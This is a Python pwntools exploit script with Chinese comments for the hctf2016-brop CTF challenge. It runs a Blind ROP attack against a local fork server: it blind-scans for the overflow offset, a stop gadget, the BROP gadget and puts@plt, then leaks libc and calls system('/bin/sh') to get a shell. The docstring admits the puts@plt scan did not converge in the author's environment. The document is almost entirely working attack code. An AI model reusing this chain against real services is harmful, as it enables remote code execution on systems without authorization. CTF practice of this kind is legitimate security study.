#!/usr/bin/env python3
"""2A 中级题：BROP（Blind ROP）—— ctf-wiki 示例 hctf2016-brop。

题目（`challenges/brop/main.c`）：`read(0, buf, 1024)` 写进 `char buf[50]`，可溢出；
服务由 `socat tcp-l:9999,reuseaddr,fork exec:./brop` 提供，每个连接 fork 一个子进程，
**子进程崩了父进程还在**——这是 BROP 的前提（可以反复试错）。

BROP 的关键思想：看不到二进制也能打。分四步盲探：
  1. 溢出偏移：不断加长输入，直到不再打印 "No password"（说明返回地址被覆盖、崩了）；
  2. stop gadget：一个会让进程"卡住"的地址（阻塞在 read 上），用来判断"控制流跳过去了"；
  3. BROP gadget（`__libc_csu_init` 里那段 pop rbx/rbp/r12/r13/r14/r15; ret），
     从它 +9 的位置能拿到 `pop rdi; ret`，用来给 puts 传参；
  4. puts@plt：拿 ELF 头（0x400000）当参数，能吐出 `\\x7fELF` 的那个候选地址。

拿到 puts 的地址后泄漏 `puts@got` → 算 libc base → system("/bin/sh")。

说明：本脚本的前四步是"盲扫"，和第 5 步的 `puts_got`（来自我们自己编译出的二进制）
分开标注；真实场景里 `puts_got` 要靠第 4 步之后 dump 代码来找。

状态：偏移、stop gadget、BROP gadget 三步在本机能扫出来，但第 4 步 puts@plt 的
盲扫在本机 fork 服务器上不收敛（每次探测要 0.2s 以上，8192 个候选在并发下会触发
容器 OOM）。因此本脚本保留为"可复现的实现"，结果记录见 docs/evidence/brop_probe.txt。
"""
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from pwn import ELF, context, log, p64, remote, u64

HOST, PORT = "127.0.0.1", 9999
WAIT = 0.06                 # 单次探测的等待时间（fork 服务器每次都是新进程，可以压很低）
WORKERS = 4                # 并发探测数：盲扫 8192 个地址必须并行，否则要十几分钟
SCAN_LO, SCAN_HI = 0x400000, 0x402000   # 盲扫范围
PROMPT = b"password?\n"

context.update(arch="amd64", bits=64, os="linux", log_level="warning")


def connect(retries: int = 4):
    for i in range(retries):
        try:
            return remote(HOST, PORT, timeout=WAIT)
        except Exception:
            time.sleep(0.05 * (i + 1))
    raise EOFError("connect failed")


def probe(payload: bytes, wait: float = WAIT):
    """返回 (state, data)：survive=正常打印、stop=卡住、crash=连接断开。"""
    try:
        sh = connect()
        sh.recvuntil(PROMPT)
        sh.send(payload)
        time.sleep(wait)
        data = sh.recv(timeout=wait)
        alive = sh.connected()
        sh.close()
    except EOFError:
        return "crash", b""
    except Exception:
        return "crash", b""
    if b"No password" in data or b"Do not dump" in data:
        return "survive", data
    if alive:
        return "stop", data
    return "crash", data



def scan_hits(addrs, fn, workers: int = WORKERS, chunk: int = 384):
    """并发探测，按地址升序**逐个产出**命中的地址（供调用方做二次验证）。"""
    with ThreadPoolExecutor(max_workers=workers) as ex:
        for i in range(0, len(addrs), chunk):
            batch = addrs[i:i + chunk]
            futs = [ex.submit(fn, a) for a in batch]
            for addr, fut in zip(batch, futs):
                try:
                    if fut.result():
                        yield addr
                except Exception:
                    continue


def find_offset(limit: int = 300) -> int:
    for i in range(1, limit):
        state, _ = probe(b"a" * i, wait=0.15)
        if state == "crash":
            return i - 1
    raise SystemExit("找不到溢出偏移")


def find_stop(lo=SCAN_LO, hi=SCAN_HI):
    def hit(addr):
        state, _ = probe(b"a" * OFFSET + p64(addr) + p64(0) * 4)
        return state == "stop"

    for addr in scan_hits(range(lo, hi), hit):
        # 再确认一次，排除并发时序造成的假阳性
        state, _ = probe(b"a" * OFFSET + p64(addr) + p64(0) * 4)
        if state == "stop":
            return addr
    raise SystemExit("找不到 stop gadget")


def find_brop_gadget(stop: int, lo=SCAN_LO, hi=SCAN_HI):
    def hit(addr):
        # 六个 pop 之后回到 stop，说明这是一条 pop;ret 链
        state, _ = probe(b"a" * OFFSET + p64(addr) + p64(0) * 6 + p64(stop))
        return state == "stop"

    for addr in scan_hits(range(lo, hi), hit):
        # 二次验证：换成垃圾填充，真正的 pop 链会把它弹进 rip → 崩
        state2, _ = probe(b"a" * OFFSET + p64(addr) + b"a" * 80)
        if state2 == "crash":
            return addr
        log.info("候选 %#x 验证未通过，继续", addr)
    raise SystemExit("找不到 BROP gadget")


def find_puts_plt(rdi_ret: int, stop: int, lo=SCAN_LO, hi=SCAN_HI) -> int:
    def hit(addr):
        _, data = probe(b"a" * OFFSET + p64(rdi_ret) + p64(0x400000) + p64(addr) + p64(stop))
        return data.startswith(b"\x7fELF")

    for addr in scan_hits(range(lo, hi), hit):
        return addr
    raise SystemExit("找不到 puts@plt")


def main() -> int:
    global OFFSET
    log.info("目标 %s:%d", HOST, PORT)
    OFFSET = find_offset()
    log.success("溢出偏移 = %d", OFFSET)

    stop = find_stop()
    log.success("stop gadget = %#x", stop)

    brop_gadget = find_brop_gadget(stop)
    rdi_ret = brop_gadget + 9
    log.success("BROP gadget = %#x；pop rdi; ret = %#x", brop_gadget, rdi_ret)

    puts_plt = find_puts_plt(rdi_ret, stop)
    log.success("puts@plt = %#x", puts_plt)

    elf = ELF("challenges/brop/brop", checksec=False)
    puts_got = elf.got["puts"]
    libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
    log.info("本地已知：puts@got = %#x；运行时 libc puts = %#x", puts_got, libc.symbols["puts"])

    state, data = probe(b"a" * OFFSET + p64(rdi_ret) + p64(puts_got)
                        + p64(puts_plt) + p64(stop), wait=0.5)
    leaked = u64(data[:8].ljust(8, b"\x00"))
    log.success("泄漏 puts = %#x", leaked)
    base = leaked - libc.symbols["puts"]
    log.success("libc base = %#x（页对齐检查 %s）", base, "通过" if base & 0xFFF == 0 else "失败")
    system = base + libc.symbols["system"]
    binsh = base + next(libc.search(b"/bin/sh\x00"))

    sh = connect()
    sh.recvuntil(PROMPT)
    sh.send(b"a" * OFFSET + p64(rdi_ret) + p64(binsh) + p64(system) + p64(stop))
    time.sleep(0.4)
    sh.sendline(b"echo BROP_OK; id")
    out = sh.recvrepeat(1.5).decode("utf-8", "replace")
    print(out)
    sh.close()
    ok = "BROP_OK" in out
    print(f"[{'✓' if ok else '✗'}] BROP {'成功' if ok else '失败'}")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
